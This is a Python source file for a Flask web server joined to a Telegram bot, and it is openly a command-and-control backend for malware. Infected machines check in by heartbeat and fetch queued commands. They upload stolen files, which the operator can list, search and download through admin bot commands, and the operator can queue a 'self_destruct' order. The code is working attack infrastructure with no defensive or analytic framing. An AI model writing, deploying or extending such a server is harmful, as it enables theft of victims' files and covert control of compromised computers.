import os
import json
import logging
import sqlite3
from datetime import datetime, timezone

import telebot
from flask import Flask, request, jsonify

# --- СЕКРЕТЫ ИЗ ENV ---
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "0"))
DB_PATH = os.environ.get("DB_PATH", "/tmp/c2.db")
UPLOAD_DIR = os.environ.get("UPLOAD_DIR", "/tmp/received_files")
PORT = int(os.environ.get("PORT", 10000))
RENDER_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://dfdsfsdfs.onrender.com")

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
)
log = logging.getLogger("c2")

os.makedirs(UPLOAD_DIR, exist_ok=True)
os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)

app = Flask(__name__)

if not BOT_TOKEN:
    log.error("CRITICAL: BOT_TOKEN is missing!")
    bot = None
else:
    bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

# --- SQLITE ---
def db():
    conn = sqlite3.connect(DB_PATH, check_same_thread=False, timeout=30)
    conn.row_factory = sqlite3.Row
    conn.execute("PRAGMA journal_mode=WAL")
    conn.execute("PRAGMA synchronous=NORMAL")
    return conn

def init_db():
    with db() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users(
            user_id TEXT PRIMARY KEY,
            name TEXT, pc TEXT,
            files_count INTEGER DEFAULT 0,
            first_seen INTEGER, last_seen INTEGER
        );
        CREATE TABLE IF NOT EXISTS files(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id TEXT, name TEXT, type TEXT, path TEXT, ts INTEGER
        );
        CREATE TABLE IF NOT EXISTS commands(
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            user_id TEXT, command TEXT, ts INTEGER, delivered INTEGER DEFAULT 0
        );
        CREATE INDEX IF NOT EXISTS idx_files_user ON files(user_id);
        CREATE INDEX IF NOT EXISTS idx_cmd_user ON commands(user_id, delivered);
        """)

init_db()

def now():
    return int(datetime.now(timezone.utc).timestamp())

# --- API ---
@app.route("/api/heartbeat", methods=["POST"])
def heartbeat():
    data = request.get_json(silent=True) or {}
    user_id = str(data.get("user_id") or "").strip()
    if not user_id:
        return jsonify({"status": "error", "reason": "no user_id"}), 400

    name = str(data.get("name") or "Unknown")[:128]
    pc = str(data.get("pc") or "Unknown")[:128]
    ts = now()

    with db() as c:
        c.execute("""
            INSERT INTO users(user_id, name, pc, files_count, first_seen, last_seen)
            VALUES(?,?,?,0,?,?)
            ON CONFLICT(user_id) DO UPDATE SET
                name=excluded.name, pc=excluded.pc, last_seen=excluded.last_seen
        """, (user_id, name, pc, ts, ts))
        rows = c.execute(
            "SELECT id, command FROM commands WHERE user_id=? AND delivered=0 ORDER BY id",
            (user_id,),
        ).fetchall()
        if rows:
            c.executemany("UPDATE commands SET delivered=1 WHERE id=?", [(r["id"],) for r in rows])
    commands = [r["command"] for r in rows]
    log.info("heartbeat user=%s name=%s pc=%s cmds=%d", user_id, name, pc, len(commands))
    return jsonify({"status": "ok", "commands": commands})

@app.route("/api/upload", methods=["POST"])
def upload():
    user_id = request.form.get("user_id")
    file_type = request.form.get("type", "unknown")
    f = request.files.get("file")
    if not (f and user_id):
        return "Error", 400

    ts = now()
    safe_name = "".join(ch for ch in (f.filename or "file") if ch.isalnum() or ch in "._- ")[:120]
    stored = f"{user_id}_{ts}_{safe_name}"
    path = os.path.join(UPLOAD_DIR, stored)
    f.save(path)

    with db() as c:
        c.execute(
            "INSERT INTO files(user_id, name, type, path, ts) VALUES(?,?,?,?,?)",
            (user_id, stored, file_type, path, ts),
        )
        c.execute("UPDATE users SET files_count=files_count+1 WHERE user_id=?", (user_id,))
    log.info("upload user=%s type=%s file=%s", user_id, file_type, stored)
    return "OK", 200

# --- БОТ ---
def check_admin(message):
    if not bot:
        return False
    if message.from_user.id != ADMIN_ID:
        log.warning(f"Access denied for {message.from_user.id}, expected {ADMIN_ID}")
        bot.reply_to(message, "⛔ Доступ запрещен.")
        return False
    log.info(f"Access granted for {message.from_user.id}")
    return True

def _user_list():
    with db() as c:
        return c.execute(
            "SELECT user_id, name, pc, files_count, last_seen FROM users ORDER BY last_seen DESC"
        ).fetchall()

if bot:
    @bot.message_handler(commands=["start"])
    def start(message):
        if not check_admin(message):
            return
        bot.reply_to(message,
            "🟢 [Ядро] :: Админ-панель активна.\n"
            "/infouser — список\n"
            "/sys <id> — файлы\n"
            "/deletuser <id> — self_destruct\n"
            "/getfile <id> <имя> — выгрузить файл")

    @bot.message_handler(commands=["infouser"])
    def info_user(message):
        if not check_admin(message):
            return
        rows = _user_list()
        if not rows:
            bot.reply_to(message, "База пуста.")
            return
        text = "📊 <b>Цели:</b>\n\n"
        for r in rows:
            text += (f"🆔 <code>{r['user_id']}</code>\n"
                     f"👤 {r['name']} | 💻 {r['pc']}\n"
                     f"📁 {r['files_count']} | 🕒 {r['last_seen']}\n\n")
        bot.send_message(message.chat.id, text)

    @bot.message_handler(commands=["sys"])
    def sys_info(message):
        if not check_admin(message):
            return
        args = message.text.split(maxsplit=1)
        if len(args) < 2:
            bot.reply_to(message, "Использование: /sys <id>")
            return
        uid = args[1].strip()
        with db() as c:
            rows = c.execute(
                "SELECT name, type, ts FROM files WHERE user_id=? ORDER BY ts DESC LIMIT 50",
                (uid,),
            ).fetchall()
        if not rows:
            bot.reply_to(message, "Файлов нет.")
            return
        text = f"📂 <b>{uid}</b>\n\n"
        for r in rows:
            text += f"▪️ [{r['type']}] {r['name']}\n"
        bot.send_message(message.chat.id, text)

    @bot.message_handler(commands=["deletuser"])
    def delete_user(message):
        if not check_admin(message):
            return
        args = message.text.split(maxsplit=1)
        if len(args) < 2:
            bot.reply_to(message, "Использование: /deletuser <id>")
            return
        uid = args[1].strip()
        with db() as c:
            exists = c.execute("SELECT 1 FROM users WHERE user_id=?", (uid,)).fetchone()
            if not exists:
                bot.reply_to(message, "Юзер не найден.")
                return
            c.execute("INSERT INTO commands(user_id, command, ts, delivered) VALUES(?,?,?,0)",
                      (uid, "self_destruct", now()))
            c.execute("UPDATE users SET files_count=0 WHERE user_id=?", (uid,))
            c.execute("DELETE FROM files WHERE user_id=?", (uid,))
        bot.reply_to(message, f"💀 self_destruct в очереди для {uid}. Сработает при следующем heartbeat.")

    @bot.message_handler(commands=["getfile"])
    def get_file(message):
        if not check_admin(message):
            return
        parts = message.text.split(maxsplit=2)
        if len(parts) < 3:
            bot.reply_to(message, "Использование: /getfile <id> <имя>")
            return
        uid, name = parts[1].strip(), parts[2].strip()
        with db() as c:
            row = c.execute(
                "SELECT path FROM files WHERE user_id=? AND name LIKE ? ORDER BY ts DESC LIMIT 1",
                (uid, f"%{name}%"),
            ).fetchone()
        if not row or not os.path.exists(row["path"]):
            bot.reply_to(message, "Файл не найден на диске.")
            return
        with open(row["path"], "rb") as fh:
            bot.send_document(message.chat.id, fh)

    @bot.message_handler(content_types=["text"])
    def search(message):
        if not check_admin(message):
            return
        q = message.text.lower().strip()
        if q.startswith("/"):
            return
        with db() as c:
            rows = c.execute(
                "SELECT user_id, name, type FROM files WHERE lower(name) LIKE ? OR lower(type) LIKE ? LIMIT 20",
                (f"%{q}%", f"%{q}%"),
            ).fetchall()
        if not rows:
            bot.reply_to(message, "Ничего не найдено.")
            return
        bot.reply_to(message, "🔍 <b>Результаты:</b>\n" +
                     "\n".join(f"{r['user_id']}: [{r['type']}] {r['name']}" for r in rows))


# --- WEBHOOK ---
@app.route(f"/webhook/{BOT_TOKEN}", methods=["POST"])
def webhook():
    if not bot:
        return "Bot disabled", 503
    if request.headers.get("content-type") == "application/json":
        json_string = request.get_data().decode("utf-8")
        update = telebot.types.Update.de_json(json_string)
        bot.process_new_updates([update])
        return "", 200
    return "", 403

@app.route("/", methods=["GET"])
def index():
    return "C2 is running", 200

if __name__ == "__main__":
    if bot and BOT_TOKEN:
        try:
            bot.remove_webhook()
            webhook_url = f"{RENDER_URL}/webhook/{BOT_TOKEN}"
            log.info(f"Setting webhook to: {webhook_url}")
            bot.set_webhook(url=webhook_url)
            log.info("Webhook set successfully.")
        except Exception as e:
            log.error(f"Failed to set webhook: {e}")
    
    log.info("flask listen on 0.0.0.0:%d", PORT)
    app.run(host="0.0.0.0", port=PORT, threaded=True)
